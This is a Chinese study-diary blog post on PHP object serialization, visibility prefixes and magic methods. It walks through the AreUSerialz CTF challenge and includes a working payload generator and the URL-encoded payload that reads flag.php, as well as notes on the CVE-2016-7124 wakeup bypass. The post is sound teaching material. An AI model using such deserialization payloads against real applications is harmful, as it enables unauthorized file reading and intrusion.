---
title: "PHP序列化学习日记 Day 02 — 对象序列化、可见性与直接构造注入"
date: 2026-12-29 13:40:00
tags:
  - 学习日记
  - PHP反序列化
  - POP链
  - 魔术方法
  - CTF
categories: PHP反序列化学习
---

# PHP 序列化学习日记 · Day 02

> 昨天啃完"字符串逃逸"（被替换弄脏的串），今天换类型：**用户输入直接被 unserialize 吃掉**——不用逃逸，直接凭空构造一个序列化对象送进去。
> 目标题：[网鼎杯 2020 青龙组] AreUSerialz。

## 今天的任务清单

| 序 | 任务 | 状态 |
|---|---|---|
| 1 | 对象序列化 dump + 观察属性名差异 | ☐ |
| 2 | 可见性三兄弟：public/protected/private 的 `\x00` 前缀 | ☐ |
| 3 | 魔术方法触发时机表（谁在什么时候被自动调用） | ☐ |
| 4 | AreUSerialz 全流程复现 | ☐ |
| 5 | 拆解：这题的两个 bypass 各自挡住什么 | ☐ |

## 一、对象序列化：数组到对象就多了一层"户口本"

昨天 dump 过：

```
serialize((object)["age"=>18])
→ O:8:"stdClass":1:{s:3:"age";i:18;}
   │ │    │       │  │        └ 值
   │ │    │       │  └ 属性名:长度:"名字"
   │ │    │       └ 属性个数
   │ │    └ 类名(8字符: s-t-d-C-l-a-s-s)
   │ └ 长度声明
   └ 对象类型标记
```

数组是 `a:N:{}`，对象是 `O:长度:"类名":N:{}`——**多了类名**，这就是"户口本"。反序列化时 PHP 拿着类名去找类定义：
- 类存在 → 还原成该类对象，属性照搬；**方法不存**（方法在类里，不在序列化串里）
- 类不存在 → 变成 `__PHP_Incomplete_Class`，属性还在，但魔术方法不会触发

**实验 1（php 脚本文件跑(或者在线php网站运行代码段）**：

```php
<?php
class User {
    public    $pub  = 1;
    protected $pro  = 2;
    private   $pri  = 3;
}
echo serialize(new User());
```

输出（注意属性名）：

```
O:4:"User":3:{s:3:"pub";i:1;s:6:"*pro";i:2;s:9:"Userpri";i:3;}
```

肉眼看 `s:6:"*pro"` 和 `s:9:"Userpri"` 有点怪（`*pro` 才 4 个字符怎么声明 6？）——**因为里面藏了不可见字符 `\x00`（十六进制 0x00）**。十六进制查看才能真正看到。

## 二、可见性三兄弟：`\x00` 前缀规则

| 声明 | 序列化后的属性名 | 长度变化 |
|---|---|---|
| `public $a` | `s:1:"a"` | 原名，无变化 |
| `protected $a` | `s:4:"\x00*\x00a"` | 前后各插一个 `\x00`，中间夹 `*` |
| `private $a` | `s:7:"\x00User\x00a"` | 前面插 `\x00`+**类名**+`\x00` |

**为什么是 0x00**：不可打印字符，浏览器/终端里看不见，但字节真实存在、长度真实计入。三个推论：

1. **手写序列化串时必须补 `\x00`**，漏了就是"名字对不上"，属性还原不上 → 但 PHP 7.1+ **对属性类型不敏感**
2. `\x00` 让 `is_valid()`（正则判可打印字符）这类检查天生检测得到 protected/private——****
3. URL/HTTP 传输时 `\x00` = `%00`，手工构造 payload 时别忘编码

**实验 2：亲手看到 `\x00`**

```php
<?php
class User { public $pub = 1; protected $pro = 2; private $pri = 3; }
$s = serialize(new User());
for ($i = 0; $i < strlen($s); $i++) {
    $c = $s[$i];
    $mark = (ord($c) === 0) ? '<<<\x00>>>' : (ctype_print($c) ? $c : '.');
    printf("%3d: %02X %s\n", $i, ord($c), $mark);
}
```

在 `s:6:"` 之后你会看到 `00 2A 70 72 6F 00` —— `\x00 * p r o \x00`，6 字节对上声明。**做过这一步，`\x00 前缀"就不是背的，是亲眼见过的。**

## 三、魔术方法触发时机表（POP 链的地基）

魔术方法 = **你从不手动调用、PHP 在特定时机自动调用**的方法。反序列化题的全部戏码都在"某个时机自动触发了危险动作"。

| 方法 | 自动触发时机 | CTF 中的典型利用 |
|---|---|---|
| `__destruct()` | 对象销毁 / 脚本结束 | **最常用入口**：进程结束时对可控对象调用任意析构逻辑 |
| `__wakeup()` | `unserialize()` 还原对象时 | 入口 or 障碍（见 CVE-2016-7124 属性数绕过） |
| `__toString()` | 对象被当字符串用（echo/拼接/strcmp） | 读文件、报错外带 |
| `__get($name)` | 访问不可见/不存在属性 | 链式跳板 |
| `__set($n,$v)` | 给不可见属性赋值 | 链式跳板 |
| `__call($n,$a)` | 调用不可见/不存在方法 | 链式跳板 |
| `__invoke()` | 对象被当函数调用 `$obj()` | 链式跳板 |
| `__construct()` | `new` 时 | 一般不是注入点（unserialize 不触发它！） |

**重要反常识**：`unserialize()` **不触发** `__construct()`（对象不是 new 出来的，是"还原"出来的）；但**触发** `__wakeup()`，且脚本结束时**必定触发** `__destruct()`。这两条是构造 payload 时的"起手两个落点"。

**实验 3：触发时机肉眼验证**

```php
<?php
class T {
    public function __wakeup()   { echo "  [wakeup]\n"; }
    public function __destruct() { echo "  [destruct]\n"; }
    public function __construct(){ echo "  [construct]\n"; }
    public function __toString() { return "T\n"; }
}
echo "1) new:\n";        $a = new T();
echo "2) unserialize:\n";$b = unserialize(serialize($a));
echo "3) toString:\n";   echo $b;        // 对象当字符串echo → __toString
echo "4) end:\n";        unset($a, $b);  // 此处触发两个destruct
```

输出会清晰显示：`new` 只触发 construct；`unserialize` 只触发 wakeup；destruct 在最后统一收尾。**这三行输出比十篇文章都直观。**

## 四、真题：[网鼎杯 2020 青龙组] AreUSerialz

### 源码（题目直接给，白盒）

```php
<?php
include("flag.php");
highlight_file(__FILE__);
class FileHandler {
    protected $op;
    protected $filename;
    protected $content;

    function __construct() {
        $op = "1"; $filename = "/tmp/tmpfile"; $content = "Hello World!";
        $this->process();
    }
    public function process() {
        if($this->op == "1") {
            $this->write();
        } else if($this->op == "2") {
            $res = $this->read();
            $this->output($res);
        } else {
            $this->output("Bad Hacker!");
        }
    }
    private function write() { /* 写文件,与 flag 无关 */ }
    private function read() {
        $res = file_get_contents($this->filename);
        ...
    }
    private function output($data) { echo $data; }
    public function __destruct() {
        if($this->op === "2") $this->op = "1";   // 陷阱!
        $this->process();
    }
}
function is_valid($s) {
    for($i = 0; $i < strlen($s); $i++)
        if(!(ord($s[$i]) >= 32 && ord($s[$i]) <= 125))
            return false;                         // 检查全部为可见ASCII
    return true;
}
if(is_valid($_GET['str'])) {
    $obj = unserialize($_GET['str']);             // ← 注入点: GET 参数直接进 unserialize
}
```

### 审计：两个关卡 + 一个陷阱

| 关卡 | 代码 | 拦什么 | 解法 |
|---|---|---|---|
| ① is_valid | 全串必须可见 ASCII（32~125） | protected/private 的 `\x00`（0x00 不可见）会直接死 | **PHP 7.1+ 对属性可见性不敏感**：构造时把类写成 `public $op; public $filename; public $content;`，生成的串纯可见字符，但反序列化照样赋值成功 |
| ② op 值路由 | `__destruct` 里 `if($this->op === "2") $this->op = "1";` | 字符串 `"2"` 会被改回 `"1"` → 走 write 分支 | **PHP 弱类型**：`"2"`(字符串) 传整数 `2`，`===  "2"` 为 false（类型不同）不改写；process 里 `== "2"` 为 true → 走 read 分支。**同一变量吃两种比较的差** |
| ③ 目标 | read 里 `file_get_contents($this->filename)` | — | filename = `"flag.php"`（和 include 的同路径；拿不到就扫 `/flag` 等常见位置） |

### payload 生成（本地三行）

```php
<?php
class FileHandler { public $op = 2; public $filename = "flag.php"; public $content = "x"; }
echo urlencode(serialize(new FileHandler()));
```

输出：

```
O%3A11%3A%22FileHandler%22%3A3%3A%7Bs%3A2%3A%22op%22%3Bi%3A2%3Bs%3A8%3A%22filename%22%3Bs%3A8%3A%22flag.php%22%3Bs%3A7%3A%22content%22%3Bs%3A1%3A%22x%22%3B%7D
```

浏览器访问 `?str=<上面这串>` → read 分支执行 `file_get_contents("flag.php")` → 输出 flag.php 源码（flag 在里面）。注意 `op` 是 `i:2`（整数）不是 `s:1:"2"`——这就是关卡②的钥匙。

### 这题和 piapiapia 的区别

| | piapiapia（Day1） | AreUSerialz（Day2） |
|---|---|---|
| 序列化串从哪来 | **服务端自己 serialize** 存库，我们只能污染其中的值 | **我们直接提交整个串**，unserialize 原样吃 |
| 攻击动作 | 让"值"越界变成结构（逃逸） | 让"结构"直接表达我们的意图（构造） |
| 关键技能 | 长度算术 + 闭合语法 | 类结构仿写 + 可见性/弱类型绕过 |
| 触发链 | 程序正常流程读库触发 | `__destruct` 在脚本结束时自动触发 |

一句话：**Day1 是"在别人的串里偷渡"，Day2 是"整串快递自己发"。**

## 五、判定信号更新

| 源码里看到 | 联想 | 今天覆盖 |
|---|---|---|
| `serialize()` 后有替换/过滤（Day1） | 字符串逃逸 | ✅ |
| **`unserialize($用户输入)`** | **直接构造对象**（今天） | ✅ |
| `__destruct`/`__wakeup`/`__toString` 链 | POP 链 | ⭐ 明日主攻 |
| `__wakeup` 内有校验逻辑 | CVE-2016-7124：属性个数声明大于真实属性数时**跳过 wakeup**（`O:4:"Test":2:{...}` 只写 1 个属性） | 明日 |
| 可打印字符检查（is_valid 同款） | public 仿写绕过（PHP7.1+） | ✅ 今天 |
| `===` 与 `==` 混用 | 弱类型差值绕过（int 2 vs string "2"） | ✅ 今天 |

## 六、今日收获

1. **对象序列化只搬属性不搬方法**：类是户口本，方法住类里；所以构造 payload 只需要仿属性，类名写对即可。
2. **protected/private 的 `\x00` 前缀**是可见字符检查的天敌，也是手写串最容易漏的字节；PHP 7.1+ 的"类型不敏感"绕过要会，但**老版本 PHP（靶场 5.x）必须老老实实写 `\x00`**——两套都要练。
3. **魔术方法是自动触发器**：unserialize 不碰 construct 但必碰 wakeup；脚本结束必碰 destruct。落点想清楚，payload 就有了着力处。
4. **`===` 和 `==` 混用经常是设计漏洞的"针眼"**：同一变量，构造时选 int，两个比较各取所需。
5. unserialize 一个不存在类名的串不会报错，给 `__PHP_Incomplete_Class`——这是"瞎构造也能过"和"魔术方法不触发"的原因。

## 附录：Day 02 全部可复跑实验（存 .php 文件执行）

```php
<?php
// exp1: 三种可见性一次 dump
class User { public $pub=1; protected $pro=2; private $pri=3; }
$s = serialize(new User());
echo $s, "\n";

// exp2: \x00 逐字节可视化
for ($i=0; $i<strlen($s); $i++)
    printf("%3d:%02X %s\n", $i, ord($s[$i]), ctype_print($s[$i])?$s[$i]:'.');
// 观察点: s:6:" 之后是 00 2A 70 72 6F 00 (\x00*\x00pro)

// exp3: 魔术方法触发时机
class T { function __wakeup(){echo"[wakeup]\n";} function __destruct(){echo"[destruct]\n";} function __construct(){echo"[construct]\n";} }
echo "-- new:\n";      new T();
echo "-- unserialize:\n"; unserialize('O:1:"T":0:{}');
echo "-- end:\n";   // destruct 在此打印

// exp4: 弱类型差值
var_dump("2" === "2", 2 === "2", 2 == "2");  // true,false,true
// AreUSerialz 的 op 就吃中间那个 false
```

